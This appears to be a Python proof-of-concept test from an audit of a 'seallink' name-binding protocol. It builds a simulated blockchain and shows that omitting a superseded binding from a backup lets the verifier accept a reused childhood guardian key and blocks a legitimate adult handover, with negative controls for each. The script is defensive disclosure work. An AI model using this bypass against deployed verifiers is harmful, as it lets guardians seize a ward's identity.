#!/usr/bin/env python3
"""PoC for H-26 [HIGH — Class I]:
Normative & runtime contradiction between D26-FORK-1 Rule (2) (extracting pre-trigger
keys from an unspent childhood 0x0c NameBinding.owner_policy) and D20-DEC-8 (minimal
{origin/1, active B_k} lifetime backup omitting superseded B_2 JSON).

Double-barrel Class I exploit on unmodified tools/seallink_verifier.py:
  1. Childhood guardian key reuse bypass (Exploit A):
     Childhood 0x0c B_2 (seq=2) binds ward to unspent P2WSH multisig 2-of-3(G1, G2, Notary).
     Path-2 0x0c B_3 (seq=3) emancipates ward onto B_3 with P2WPKH(G1) (reusing guardian G1!).
     Omitting superseded B_2 JSON (explicitly allowed by D20-DEC-8) causes tools/ L8332-8351
     to miss G1 and ADMIT State-4 emancipation under guardian key G1!
     Negative control: Including B_2 JSON in recovery_bindings REFUSES GUARDIAN_TRANSFER_PENDING!
  2. D20-DEC-8 Path-1 backup breakage (Exploit B):
     B_1 -> childhood 0x0c B_2 (unspent P2WSH) -> childhood 0x0c B_3 (P2WPKH) -> Path-1 capacity/1
     handover to 100% clean adult key P_adult.
     Omitting superseded B_2 JSON causes tools/ L7656/L9578 to fail closed ORIGIN_STATUS_INCOMPLETE!
     Negative control: Including B_2 JSON ADMITS clean P_adult!

Spec citations:
  - spec/SPEC-04-origin-and-guardianship.md §5.1 (D26-FORK-1 Rules (2)-(3), L193), §6 (L211), §6.1(2) (L253)
  - spec/SPEC-02-ledger-and-names.md §5.2 Exception 2 (L238)
Impl citations:
  - tools/seallink_verifier.py L7643-7657, L8330-8351, L9573-9578
"""
from __future__ import annotations

import copy
from typing import Any

import seallink_ref as sl
import seallink_verifier as sv

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
SIG_HEX = "300602010102010101"


def kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-h26:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def h32(label: str) -> str:
    return sl.sha256(f"poc-h26:{label}".encode("utf-8")).hex()


def bh(h: int) -> str:
    return h32(f"blk-{h}")


def make_chain(tip_h: int = 750500, now: int = 1770000000) -> dict[str, Any]:
    blks = {bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): (now - 300) - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fk = kp("funder")
    ftx = h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": bh(tip_h)},
            "end": {"height": tip_h, "hash": bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            ftx: {
                "block_hash": bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": ftx,
        "_fund_k": fk,
    }


def w_in(ch: dict[str, Any], prev_txid: str | None = None, prev_vout: int = 0, key_info: dict[str, Any] | None = None) -> dict[str, Any]:
    ptx = prev_txid or ch["_fund_txid"]
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(ptx, prev_vout, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])


def add_tx(ch: dict[str, Any], txid: str, h: int, outputs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None, opreturn_hex: str | None = None) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    ch["txs"][txid] = {
        "block_hash": bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [w_in(ch)],
        "outputs": outs,
    }


def add_name(ch: dict[str, Any], name: str, reg: dict[str, Any], owner_pol: dict[str, Any], val_obj: dict[str, Any], *, first_h: int, upd_h: int, extra_updates: list[dict[str, Any]] | None = None) -> dict[str, Any]:
    rec = sv.make_name_history(name, reg, owner_pol, val_obj, first_height=first_h, update_height=upd_h, extra_updates=extra_updates)
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec
    return rec


def add_unspent_p2wsh_first_only(ch: dict[str, Any], name: str, reg: dict[str, Any], multisig_pol: dict[str, Any], val_obj: dict[str, Any], first_h: int) -> None:
    spk_b, _ = sl.compile_script_policy(multisig_pol)
    rand_b = sl.sha256(f"rand:{name}:{reg['txid']}".encode("utf-8"))[:20]
    out_script = sl.encode_name_output("NAME_FIRSTUPDATE", spk_b, name=name.encode("utf-8"), rand=rand_b, value=sl.jcs_encode(val_obj))
    ch["names"][name] = {
        "registration": copy.deepcopy(reg),
        "updates": [
            {
                "op": "NAME_FIRSTUPDATE",
                "txid": reg["txid"],
                "vout": reg["vout"],
                "confirmed_height": first_h,
                "block_hash": bh(first_h),
                "block_time": ch["block_times"][str(first_h)],
                "firstupdate_self_funded": True,
                "owner_policy": {"kind": "unknown_unspent_spk", "spk_hex": spk_b.hex()},
                "output_script_hex": out_script.hex(),
            }
        ],
    }


def clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    assert sv.jsonschema_available() is True, "strict Draft 2020-12 jsonschema must be enabled"
    ch = make_chain(tip_h=750500)
    ki_o, ki_cred = kp("iss-o"), kp("iss-cred")
    pg0, pg1, pg2, pnot, pg3, padult = kp("pg0"), kp("pg1"), kp("pg2"), kp("pnot"), kp("pg3"), kp("padult")
    kd, ka, kc, kg1_o, kg1_gr, k_bs, k_ss, k_ss2 = (
        kp("disp"), kp("arb"), kp("chal"), kp("g1-o"), kp("g1-gr"), kp("bseal"), kp("sseal"), kp("sseal2")
    )

    iss_reg = {"txid": h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_role_pin = {"name": "id/reg", "owner_policy": ki_o["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [ki_cred["xonly"]]}}
    add_name(ch, "id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}}, first_h=748000, upd_h=748100)

    g1_reg = {"txid": h32("g1-fu"), "vout": 0}
    g1_pin = {"name": "id/g1", "owner_policy": kg1_o["owner_pol"], "registration": g1_reg}
    add_name(ch, "id/g1", g1_reg, kg1_o["owner_pol"], {"link": {"grant": kg1_gr["xonly"]}}, first_h=748000, upd_h=748100)

    vac_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    vac_spk_b, vac_ws = sl.compile_script_policy(vac_pol)
    assert vac_ws is not None
    vac_spk = vac_spk_b.hex()

    bseal_tx, sseal_tx, ros_tx, vac_tx, rseal_tx = h32("bseal"), h32("sseal"), h32("ros"), h32("vac"), h32("rseal")
    add_tx(ch, bseal_tx, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(ch, sseal_tx, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(ch, ros_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
    add_tx(ch, vac_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
    add_tx(ch, rseal_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})

    maj_t = ch["block_times"]["749200"]
    maj_salt = h32("maj-salt")
    q_one = {"den": 1, "min": 1, "num": 1}
    orig_p = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bseal_tx, "vout": 0},
        "claims": {
            "intended_name": "id/ward",
            "intended_owner_policy": pg0["owner_pol"],
            "majority_commitment": sl.clause_commit(maj_salt, {"majority_unix": maj_t}),
        },
        "genesis": GENESIS,
        "guardian_policy": {
            "appointment_delay_blocks": 144,
            "arbiter_pk": ka["pk33"],
            "challenger_pk": kc["pk33"],
            "disposer_pk": kd["pk33"],
            "quorums": {"contract_assent": q_one, "custody_change": q_one, "effect_grant": q_one, "routine_read": q_one},
            "revision": 1,
            "revision_size": 1,
            "roster_seal": {"script_policy": vac_pol, "txid": ros_tx, "vout": 0},
            "slots": [{"initial_guardian_commitment": sl.clause_commit(h32("g1-salt"), g1_pin), "slot": 1, "vacant_utxo": {"txid": vac_tx, "vout": 0}}],
        },
        "issuer": iss_role_pin,
        "name_recovery": {
            "arbiter_pk": ka["pk33"],
            "delay_blocks": 144,
            "disposer_pk": kd["pk33"],
            "mode": "dual_party_delayed",
            "recovery_seal": {"script_policy": vac_pol, "txid": rseal_tx, "vout": 0},
        },
        "network": "main",
        "origin_class": "person",
        "request_sha256": h32("req-w"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": sseal_tx, "vout": 0},
        "subject_initial_key": pg0["xonly"],
        "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [ki_cred["sk"]])
    oid = sl.object_id(orig_p)
    orig_atx = h32("orig-atx")
    add_tx(ch, orig_atx, 748300, {}, opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())

    w_reg = {"txid": h32("w-fu"), "vout": 0}
    b1_obj = {
        "binding_mode": "initial",
        "genesis": GENESIS,
        "name": "id/ward",
        "network": "main",
        "origin_id": oid,
        "owner_policy": pg0["owner_pol"],
        "registration": w_reg,
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    b1_id = sl.object_id(b1_obj)
    bind_tx = h32("w-bind")
    ch["txs"][bseal_tx]["outputs"]["0"]["spent_by_txid"] = bind_tx
    add_tx(ch, bind_tx, 748500, {}, inputs=[w_in(ch, bseal_tx, 0, key_info=k_bs)], opreturn_hex=sl.encode_opreturn(0x0c, b1_id, reg_txid_hex=w_reg["txid"], reg_vout=0).hex())
    add_name(ch, "id/ward", w_reg, pg0["owner_pol"], {"link": {"origin": oid}}, first_h=748400, upd_h=748600)

    # Childhood 0x0c (seq=2, B_2) binding ward to UNSPENT P2WSH multisig 2-of-3(pg1, pg2, pnot)
    msig_pks = sorted([pg1["pk33"], pg2["pk33"], pnot["pk33"]])
    b2_msig_pol = {"kind": "multisig", "m": 2, "pks": msig_pks}
    b2_reg = {"txid": h32("b2-child-fu"), "vout": 0}
    add_unspent_p2wsh_first_only(ch, "id/ward-child", b2_reg, b2_msig_pol, {"link": {"origin": oid}}, first_h=748650)
    b2_obj = {
        "binding_mode": "recovery",
        "genesis": GENESIS,
        "name": "id/ward-child",
        "network": "main",
        "next_recovery_policy": vac_pol,
        "next_recovery_vout": 1,
        "origin_id": oid,
        "owner_policy": b2_msig_pol,
        "registration": b2_reg,
        "seq": 2,
        "supersedes_binding_id": b1_id,
        "type": "seallink-name-binding/1",
    }
    b2_id = sl.object_id(b2_obj)
    rec1_tx = h32("rec1-child-0x0c")
    ch["txs"][rseal_tx]["outputs"]["0"]["spent_by_txid"] = rec1_tx
    add_tx(
        ch, rec1_tx, 748700,
        {"1": {"script_pubkey_hex": vac_spk, "value_sat": 1000}},
        inputs=[{"prev_txid": rseal_tx, "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}],
        opreturn_hex=sl.encode_opreturn(0x0c, b2_id, reg_txid_hex=b2_reg["txid"], reg_vout=0).hex(),
    )
    # B_2 promotes at 748844 (< maj_t at 749200 -> childhood 0x0c!).

    v = sv.Tier1Verifier(trusted_origin_issuer_pins=[iss_pin], enabled_modules=sv.ALL_OPTIONAL_MODULES)

    # ==================================================================
    # EXPLOIT A [Class I]: Path-2 0x0c (seq=3, B_3) reuses childhood guardian key pg1
    # (from unspent B_2's 2-of-3(pg1, pg2, pnot))!
    #   - With D20-DEC-8 minimal backup {origin/1, active B_3} (omitting superseded B_2 JSON):
    #     tools/ ADMITS State-4 emancipation under guardian key pg1!!
    #   - Negative control (including superseded B_2 JSON):
    #     tools/ REFUSES GUARDIAN_TRANSFER_PENDING!
    # ==================================================================
    ch_a = copy.deepcopy(ch)
    b3_reg = {"txid": h32("b3-emanc-fu"), "vout": 0}
    add_name(ch_a, "id/ward-emanc", b3_reg, pg1["owner_pol"], {"link": {"origin": oid}}, first_h=749210, upd_h=749250)
    b3_obj = {
        "binding_mode": "recovery",
        "genesis": GENESIS,
        "name": "id/ward-emanc",
        "network": "main",
        "next_recovery_policy": vac_pol,
        "next_recovery_vout": 1,
        "origin_id": oid,
        "owner_policy": pg1["owner_pol"],
        "registration": b3_reg,
        "seq": 3,
        "supersedes_binding_id": b2_id,
        "type": "seallink-name-binding/1",
    }
    rec2_tx = h32("rec2-emanc-0x0c")
    ch_a["txs"][rec1_tx]["outputs"]["1"]["spent_by_txid"] = rec2_tx
    add_tx(
        ch_a, rec2_tx, 749220,
        {"1": {"script_pubkey_hex": vac_spk, "value_sat": 1000}},
        inputs=[{"prev_txid": rec1_tx, "prev_vout": 1, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}],
        opreturn_hex=sl.encode_opreturn(0x0c, sl.object_id(b3_obj), reg_txid_hex=b3_reg["txid"], reg_vout=0).hex(),
    )
    # Minimal D20-DEC-8 backup: ONLY active B_3 (superseded B_2 omitted!)
    ob_a_min = {
        "majority_salt_hex": maj_salt,
        "name_binding_txid": bind_tx,
        "opened_majority_unix": maj_t,
        "origin": orig_env,
        "origin_anchor_txid": orig_atx,
        "recovery_bindings": [b3_obj],
    }
    st_a_exp, err_a_exp = v.verify_origin_and_status(ob_a_min, clean_ch(ch_a))
    assert err_a_exp is None and st_a_exp is not None and st_a_exp["capacity"] == "autonomous", (st_a_exp, err_a_exp)
    assert st_a_exp["effective_binding"]["owner_policy"] == pg1["owner_pol"]
    # Negative control: supplying superseded B_2 JSON blocks pg1 reuse!
    ob_a_full = {**ob_a_min, "recovery_bindings": [b2_obj, b3_obj]}
    st_a_ctrl, err_a_ctrl = v.verify_origin_and_status(ob_a_full, clean_ch(ch_a))
    assert st_a_ctrl is None and err_a_ctrl == "GUARDIAN_TRANSFER_PENDING", (st_a_ctrl, err_a_ctrl)
    print(f"PASS [Class-I exploit-A]: Omitting superseded B_2 JSON (D20-DEC-8) ADMITS childhood guardian key pg1 on Path-2 (with B_2 JSON -> {err_a_ctrl})")

    # ==================================================================
    # EXPLOIT B [Class I]: D20-DEC-8 minimal backup breakage on Path-1!
    # B_1 -> childhood 0x0c B_2 (unspent P2WSH) -> childhood 0x0c B_3 (P2WPKH pg3)
    # -> capacity/1 + clean handover to honest adult key padult!
    #   - Omitting superseded B_2 JSON: ORIGIN_STATUS_INCOMPLETE (breaks D20-DEC-8!)
    #   - Negative control (including B_2 JSON): ADMIT!
    # ==================================================================
    ch_b = copy.deepcopy(ch)
    b3_p1_reg = {"txid": h32("b3-child-p1-fu"), "vout": 0}
    add_name(ch_b, "id/ward-child2", b3_p1_reg, pg3["owner_pol"], {"link": {"origin": oid}}, first_h=748880, upd_h=748900, extra_updates=[
        {"txid": h32("p1-xfer-adult"), "confirmed_height": 749260, "owner_policy": padult["owner_pol"], "value": {}},
        {"txid": h32("p1-self-adult"), "confirmed_height": 749270, "owner_policy": padult["owner_pol"], "value": {}},
    ])
    b3_p1_obj = {
        "binding_mode": "recovery",
        "genesis": GENESIS,
        "name": "id/ward-child2",
        "network": "main",
        "next_recovery_policy": vac_pol,
        "next_recovery_vout": 1,
        "origin_id": oid,
        "owner_policy": pg3["owner_pol"],
        "registration": b3_p1_reg,
        "seq": 3,
        "supersedes_binding_id": b2_id,
        "type": "seallink-name-binding/1",
    }
    rec2_p1_tx = h32("rec2-child-p1")
    ch_b["txs"][rec1_tx]["outputs"]["1"]["spent_by_txid"] = rec2_p1_tx
    add_tx(
        ch_b, rec2_p1_tx, 748920,
        {"1": {"script_pubkey_hex": vac_spk, "value_sat": 1000}},
        inputs=[{"prev_txid": rec1_tx, "prev_vout": 1, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}],
        opreturn_hex=sl.encode_opreturn(0x0c, sl.object_id(b3_p1_obj), reg_txid_hex=b3_p1_reg["txid"], reg_vout=0).hex(),
    )
    # B_3 promotes at 749064 (< maj_t=749200 & < cap_h=749250)
    cap_p = {
        "basis_sha256": h32("cap-b"),
        "genesis": GENESIS,
        "issued_at": ch_b["block_times"]["749250"],
        "issuer": iss_role_pin,
        "network": "main",
        "next_status_policy": k_ss2["owner_pol"],
        "next_status_vout": 1,
        "origin_id": oid,
        "status_prev_outpoint": {"txid": sseal_tx, "vout": 0},
        "subject_new_owner_policy": padult["owner_pol"],
        "type": "seallink-capacity/1",
    }
    cap_env = sl.sign_envelope(cap_p, [ki_cred["sk"]])
    cap_tx = h32("cap-tx-b")
    ch_b["txs"][sseal_tx]["outputs"]["0"]["spent_by_txid"] = cap_tx
    add_tx(
        ch_b, cap_tx, 749250,
        {"1": {"script_pubkey_hex": k_ss2["p2wpkh_spk"], "value_sat": 1000}},
        inputs=[w_in(ch_b, sseal_tx, 0, key_info=k_ss)],
        opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(cap_env)).hex(),
    )
    ob_b_min = {
        "capacity_record": cap_env,
        "majority_salt_hex": maj_salt,
        "name_binding_txid": bind_tx,
        "opened_majority_unix": maj_t,
        "origin": orig_env,
        "origin_anchor_txid": orig_atx,
        "recovery_bindings": [b3_p1_obj],
    }
    st_b_exp, err_b_exp = v.verify_origin_and_status(ob_b_min, clean_ch(ch_b))
    assert st_b_exp is None and err_b_exp == "ORIGIN_STATUS_INCOMPLETE", (st_b_exp, err_b_exp)
    # Negative control: supplying superseded B_2 JSON restores clean Path-1 emancipation!
    ob_b_full = {**ob_b_min, "recovery_bindings": [b2_obj, b3_p1_obj]}
    st_b_ctrl, err_b_ctrl = v.verify_origin_and_status(ob_b_full, clean_ch(ch_b))
    assert err_b_ctrl is None and st_b_ctrl is not None and st_b_ctrl["capacity"] == "autonomous", (st_b_ctrl, err_b_ctrl)
    print(f"PASS [Class-I exploit-B]: Omitting superseded B_2 JSON bricks honest Path-1 emancipation -> {err_b_exp} (with B_2 JSON -> ADMIT)")


if __name__ == "__main__":
    main()
